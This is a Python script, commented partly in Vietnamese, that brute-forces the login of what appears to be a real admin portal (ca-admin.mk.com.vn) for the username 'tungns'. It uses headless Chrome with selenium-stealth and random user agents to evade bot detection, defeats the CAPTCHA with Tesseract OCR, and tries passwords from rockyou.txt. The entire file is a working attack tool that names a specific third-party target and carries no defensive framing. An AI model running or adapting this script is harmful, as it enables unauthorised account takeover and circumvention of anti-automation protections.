import time
import io
import os

import pytesseract
from PIL import Image, ImageEnhance, ImageFilter

from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By
from selenium_stealth import stealth
from fake_useragent import UserAgent

# ------- Configuration -------
TARGET_IP = 'MACHINE_IP'
LOGIN_URL = "https://ca-admin.mk.com.vn/#/"
WORDLIST_PATH = 'rockyou.txt'
MAX_ATTEMPTS = 100

USERNAME = 'tungns'

# ------- Tesseract Path -------
# 🔹 FIX: thêm dòng này để Python biết đường dẫn tới Tesseract
pytesseract.pytesseract.tesseract_cmd = r"C:\\Program Files\\Tesseract-OCR\\tesseract.exe"

# ------- Headless Browser Setup -------
options = Options()
user_agent = UserAgent().random
options.add_argument('--headless=new')   # new headless mode (ổn định hơn)
options.add_argument('--no-sandbox')
options.add_argument('--disable-gpu')
options.add_argument('--disable-dev-shm-usage')
options.add_argument('--start-maximized')
options.add_argument('--disable-cache')
options.add_argument(f'user-agent={user_agent}')

# Initialize the browser
driver = webdriver.Chrome(options=options)

# Bypass simple bot detection mechanisms
stealth(driver,
    languages=["en-US", "en"],
    vendor="Google Inc.",
    platform="Win32",
    webgl_vendor="Intel Inc.",
    renderer="Intel Iris OpenGL Engine",
    fix_hairline=True,
)

# ------- OCR + Brute Logic -------
def preprocess_captcha(image_bytes):
    """Enhances the CAPTCHA image for better OCR accuracy."""
    image = Image.open(io.BytesIO(image_bytes)).convert("L")  # Grayscale
    image = image.resize((image.width * 2, image.height * 2), Image.LANCZOS)
    image = image.filter(ImageFilter.SHARPEN)
    image = ImageEnhance.Contrast(image).enhance(2.0)
    image = image.point(lambda x: 0 if x < 140 else 255, '1')  # Binarize
    return image

def extract_captcha_text(image):
    """Extracts CAPTCHA text using pytesseract OCR."""
    text = pytesseract.image_to_string(
        image,
        config='--psm 7 -c tessedit_char_whitelist=ABCDEFGHIJKLMNOPQRSTUVWXYZ23456789'
    )
    return text.strip().replace(" ", "").replace("\n", "").upper()

def try_login(password):
    """Attempts login with the given password and returns result."""
    driver.get(LOGIN_URL)
    time.sleep(2)  # 🔹 tăng delay để trang load hoàn toàn

    # Lấy CAPTCHA image
    captcha_img = driver.find_element(By.TAG_NAME, "img")
    captcha_bytes = captcha_img.screenshot_as_png

    captcha_image = preprocess_captcha(captcha_bytes)
    captcha_text = extract_captcha_text(captcha_image)

    print(f"[CAPTCHA OCR] => {captcha_text}")

    # Điền form
    user_field = driver.find_element(By.ID, "username")
    pass_field = driver.find_element(By.ID, "password")
    captcha_field = driver.find_element(By.ID, "captcha_input")

    # 🔹 Clear trước khi nhập
    user_field.clear()
    pass_field.clear()
    captcha_field.clear()

    user_field.send_keys(USERNAME)
    pass_field.send_keys(password)
    captcha_field.send_keys(captcha_text)

    driver.find_element(By.ID, "login-btn").click()
    time.sleep(1.5)

    # Check kết quả
    if 'CAPTCHA incorrect' in driver.page_source:
        print("[-] CAPTCHA failed. Retrying...")
        return False, False

    if 'error=true' not in driver.current_url:
        print(f"[+] Login successful - Password: {password}")
        print(f"[+] URL: {driver.current_url}")
        return True, True

    print(f"[-] Login failed for password: {password}")
    return True, False

# ------- Brute-Force Loop -------
with open(WORDLIST_PATH, "r", encoding='latin-1') as wordlist:
    attempt = 0
    while attempt < MAX_ATTEMPTS:
        pwd = wordlist.readline().strip()
        if not pwd:
            break

        print(f"[{attempt+1}] Trying password: {pwd}")

        retry, success = try_login(pwd)
        if success:
            break
        elif not retry:
            continue  # retry captcha không tính attempt

        attempt += 1

driver.quit()

